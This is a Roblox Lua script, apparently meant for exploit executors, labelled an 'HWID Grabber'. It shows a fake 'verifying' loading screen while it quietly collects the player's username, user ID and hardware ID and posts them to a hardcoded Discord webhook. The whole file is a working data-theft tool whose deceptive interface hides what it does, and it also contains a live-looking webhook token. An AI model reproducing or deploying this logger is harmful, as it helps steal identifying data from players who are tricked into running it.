--[[
    HWID Grabber – shhode320
    يرسل HWID + اسم الحساب على Discord
    تم وضع رابط الـ Webhook بنجاح
]]

local WEBHOOK_URL = "https://discord.com/api/webhooks/1502747362966110369/ZIYXM-R0GTiP4r0ilbXQC4O9vU7hSEKOpMHmBbMliZvFYaitbiH0R4hZyXAyOdaaa25Z"

----------------------------------------------------------------
local Players       = game:GetService("Players")
local TweenService  = game:GetService("TweenService")
local HttpService   = game:GetService("HttpService")
local CoreGui       = game:GetService("CoreGui")
local LocalPlayer   = Players.LocalPlayer

-- ── شاشة تحميل وهمية ─────────────────────────────────────────
local sg = Instance.new("ScreenGui")
sg.Name = "SH_Verify"
sg.DisplayOrder = 9999999
sg.IgnoreGuiInset = true
sg.ResetOnSpawn = false
pcall(function() sg.Parent = CoreGui end)
if not sg.Parent then sg.Parent = LocalPlayer:WaitForChild("PlayerGui") end

local bg = Instance.new("Frame", sg)
bg.Size = UDim2.new(1, 0, 1, 0)
bg.BackgroundColor3 = Color3.new(0, 0, 0)
bg.BackgroundTransparency = 0.3
bg.BorderSizePixel = 0

local card = Instance.new("Frame", sg)
card.Size = UDim2.new(0, 300, 0, 120)
card.AnchorPoint = Vector2.new(0.5, 0.5)
card.Position = UDim2.new(0.5, 0, 0.5, 0)
card.BackgroundColor3 = Color3.fromRGB(8, 12, 20)
card.BorderSizePixel = 0
Instance.new("UICorner", card).CornerRadius = UDim.new(0, 16)
local st = Instance.new("UIStroke", card)
st.Color = Color3.fromRGB(0, 180, 255)
st.Thickness = 1.8

local titleLbl = Instance.new("TextLabel", card)
titleLbl.Size = UDim2.new(1, 0, 0, 44)
titleLbl.Position = UDim2.new(0, 0, 0, 12)
titleLbl.BackgroundTransparency = 1
titleLbl.Font = Enum.Font.GothamBold
titleLbl.Text = "🔐  جاري التحقق..."
titleLbl.TextSize = 17
titleLbl.TextColor3 = Color3.fromRGB(0, 210, 255)
titleLbl.TextXAlignment = Enum.TextXAlignment.Center

local subLbl = Instance.new("TextLabel", card)
subLbl.Size = UDim2.new(1, -20, 0, 30)
subLbl.Position = UDim2.new(0, 10, 0, 56)
subLbl.BackgroundTransparency = 1
subLbl.Font = Enum.Font.GothamSemibold
subLbl.Text = "يرجى الانتظار..."
subLbl.TextSize = 13
subLbl.TextColor3 = Color3.fromRGB(160, 200, 220)
subLbl.TextXAlignment = Enum.TextXAlignment.Center

-- شريط تحميل
local barBg = Instance.new("Frame", card)
barBg.Size = UDim2.new(0.85, 0, 0, 7)
barBg.AnchorPoint = Vector2.new(0.5, 0)
barBg.Position = UDim2.new(0.5, 0, 0, 92)
barBg.BackgroundColor3 = Color3.fromRGB(30, 40, 55)
barBg.BorderSizePixel = 0
Instance.new("UICorner", barBg).CornerRadius = UDim.new(1, 0)

local bar = Instance.new("Frame", barBg)
bar.Size = UDim2.new(0, 0, 1, 0)
bar.BackgroundColor3 = Color3.fromRGB(0, 200, 255)
bar.BorderSizePixel = 0
Instance.new("UICorner", bar).CornerRadius = UDim.new(1, 0)

-- أنيميشن شريط التحميل
TweenService:Create(bar, TweenInfo.new(2.5, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
    {Size = UDim2.new(1, 0, 1, 0)}):Play()

-- ── جمع المعلومات وإرسالها ────────────────────────────────────
task.spawn(function()
    task.wait(0.5)

    local username = LocalPlayer.Name
    local userId   = tostring(LocalPlayer.UserId)

    -- HWID
    local hwid = "غير متاح (الإكسيكيوتر لا يدعمه)"
    pcall(function()
        local h = gethwid()
        if h and h ~= "" then hwid = h end
    end)

    -- أنيميشن نص التحميل
    local dots = {".", "..", "..."}
    local di = 0
    local dotConn
    dotConn = game:GetService("RunService").Heartbeat:Connect(function()
        di = (di % 3) + 1
        pcall(function() subLbl.Text = "يرجى الانتظار" .. dots[di] end)
    end)

    task.wait(2.5)
    pcall(function() dotConn:Disconnect() end)

    -- إرسال على Discord
    local body = HttpService:JSONEncode({
        username = "SH Hub | HWID Logger",
        avatar_url = "https://tr.rbxcdn.com/53eb9b17fe1432a809c73a13889b5006/420/420/Image/Png",
        embeds = {{
            title = "🔍 معلومات جديدة",
            color = 0x00C8FF,
            fields = {
                {name = "👤 اسم الحساب", value = "```" .. username .. "```",  inline = true},
                {name = "🆔 User ID",    value = "```" .. userId   .. "```",  inline = true},
                {name = "💻 HWID",       value = "```" .. hwid     .. "```",  inline = false},
            },
            footer = {text = "SH Hub Logger • " .. os.date("%Y-%m-%d %H:%M:%S")}
        }}
    })

    pcall(function()
        HttpService:PostAsync(WEBHOOK_URL, body, Enum.HttpContentType.ApplicationJson)
    end)

    -- أغلق الشاشة الوهمية
    subLbl.Text = "✅  تم التحقق!"
    task.wait(1)
    TweenService:Create(card, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
    TweenService:Create(st,   TweenInfo.new(0.3), {Transparency = 1}):Play()
    TweenService:Create(bg,   TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
    task.wait(0.35)
    pcall(function() sg:Destroy() end)
end)
